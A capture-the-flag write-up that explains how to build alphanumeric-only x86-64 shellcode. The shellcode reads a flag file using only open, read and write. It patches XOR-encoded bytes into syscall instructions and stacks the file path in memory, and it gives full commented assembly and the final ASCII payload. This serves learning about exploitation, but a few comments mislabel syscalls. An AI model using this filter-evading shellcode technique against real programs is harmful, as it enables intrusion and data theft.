## Description
So, the constraints of only having open, read, write syscalls for the flag are still there, and on top of that, we're now limited to a reduced set of instructions. Referencing [this page](https://nets.ec/Alphanumeric_shellcode) which maps out alphanumeric shellcode, I see that we can do almost any push/pop of registers and 32 bit immediate values that are valid ascii. We can also do `XOR [reg+offset],reg`, which is the most important is it lets us write to a forward offset. 

We note that the shellcode is executed using `call rbx` by the target program, so we can use `rbx` as pointer to the start of our shellcode. We also observe that the memory has RWX permissions, and it is initialized to 0 before our shellcode gets injected. 

However, there are a two main problems: 
### Problem 1: No syscall. 
In amd64 instruction set, `syscall = 0x050f`, which is not valid ascii. So we can write code that sets up the arguments in registers, and then place a placeholder instruction sequence that takes up the same number of bytes. In my case, I used `push rax; pop rax` which takes up two bytes. Then, I XOR that part of the shellcode with `0x5d5f`, magically transforming it into the syscall. 

### Problem 2: Setting up the /proc/flag string in memory 
Since we can only push 32 bit values, and on 64 bit architecture, if we do: 
```
push 0x40404040
push 0x41414141
```
this forms two separate strings, since each one is zero extended to 64 bits. We don't have bit shift extend the string inside a single register either. So what I did was based on the same page I linked above. I used the fact that we can use `xor [rcx+offset], 0x41414141` to write 4 characters at the offset, and then do the same at offset+4 and offset+8. I had to make sure to zero out the values there by xoring with themselves first. XOR function has identity property, so XORing 0 with a value leaves the value unchanged.   

### Struggles
At first, I tried to just write an encoder that would encode the shellcode from the shellcode64 challenge with ascii, and then an ascii decoder. At this point, I didn't really understand how the instructions were assembled-- I just wrote a python script to brute force generate all the valid instructions using 1 and 2 byte ascii combinations. So I didn't even know that I could use `XOR [reg+offset], reg`. Without this, there was no way to reliably write to locations inside the buffer. As the time was running out, I tried using online encoders, but I was not able to find one that worked in time. However, I was quite intrigued by the problem so I decided to continue for late credit. 

After finding the link, which actually lays out which instructions are possible, and figuring out how to read the terrible at&t syntax, I also started using pwnlib's asm function, which made it way easier to compile the shellcode instead of just using the ./make.sh. So over the weekend I solved the problems one by one, starting from how to make the `syscall`, then how to create the string, etc etc. Probably the most satisfying flag yet. Here is my shellcode with comments: 

```c
push rsp
pop rcx /* rcx = rsp */
push rax
pop rsi /* rsi = 0  */
xor rax, qword ptr [rcx+0x60] /* zero out the existing value in this area*/
xor [rcx+0x60], rax /* zero out the existing value in this area*/
push rsi
pop rax 
xor rax, qword ptr [rcx+0x68] /* zero out the existing value in this area*/
xor [rcx+0x68], rax /* zero out the existing value in this area*/


/* write primitive */
push 0x702f2e2f /* push "/./p" */
pop rax 
xor dword ptr [rcx+0x60], eax /* write the string in memory */
push rsi
pop rax /* zero out rax again */

push 0x2f636f72 /* push "roc/" */
pop rax 
xor dword ptr [rcx+0x64], eax /* write the string in memory */
push rsi
pop rax /* zero out rax again */

push 0x67616c66 /* push "flag" */
pop rax 
xor dword ptr [rcx+0x68], eax /* write the string in memory */
push rsi
pop rax /* zero out rax again */

pop rax
pop rax
pop rax
pop rax
pop rax
pop rax
pop rax
pop rax
pop rax
pop rax
pop rax
pop rax
push rsi
pop rax
push rsp
pop rdi
/* rdi points to "/./proc/flag" */ 
/* rsi is zeroed out */ 

/* now, we need to create a syscall instruction somewhere. */
push 0x40403030 
pop rax
xor eax, 0x40406d6f /* create a syscall instruction in the rax */ 
push rax 
pop r14 /* syscall instruction in r14 */

/* now, we can write the syscall instruction after rip somewhere. */
xor [rdx+0x5e], eax
push rsi
pop rax /* zero out rax properly */  
xor al, 0x32
xor al, 0x30 /* set rax back to 2 */
/* padding for open syscall*/
push rax
pop rax

/* complete read syscall after open syscall */
push rax
push rdi
push rsi
pop rax /* rax = 0 for read syscall"*/
pop rsi /*rsi = rdi for arg2 = stack pointer*/
pop rdi /*rdi = rax for arg1 = fd*/ 
push rdx
pop r13 /*store the base address in r13*/
xor [r13+0x7c], r14 /* create the read syscall*/

push rax
push 0x40404040
pop rax
xor eax,0x4040444f
push rax
pop rdx /*rdx = 1039 (length to read)*/
pop rax 

/* padding for read syscall */
push rax
pop rax

/* complete write syscall after read syscall */
push r12
pop rax /*rax = 1 for write syscall*/
push r12
pop rdi /*rdi = 0, arg1 = stdin*/
push rsp
pop rsi /* arg2 = buf (arg3 already set)*/
xor [rcx+0x20], r14 /* create the read syscall*/

/*now we have to NOP for by 20 bytes*/ 
push rax
pop rax
push rax
pop rax
push rax
pop rax
push rax
pop rax
push rax
pop rax
push rax
pop rax
push rax
pop rax
push rax
pop rax
push rax
pop rax
push rax
pop rax

/*placeholder for final syscall*/
push rax
pop rax
```



## Exploit

```
TYP^H3A\`H1A\`VXH3AhH1Ahh/./pX1A\`VXhroc/X1AdVXhflagX1AhVXXXXXXXXXXXXXVXT_h00@@X5om@@PA^1B^VX4240PXPWVX^_RA]M1u|Ph@@@@X5OD@@PZXPXATXAT_T^L1q PXPXPXPXPXPXPXPXPXPXPX
```
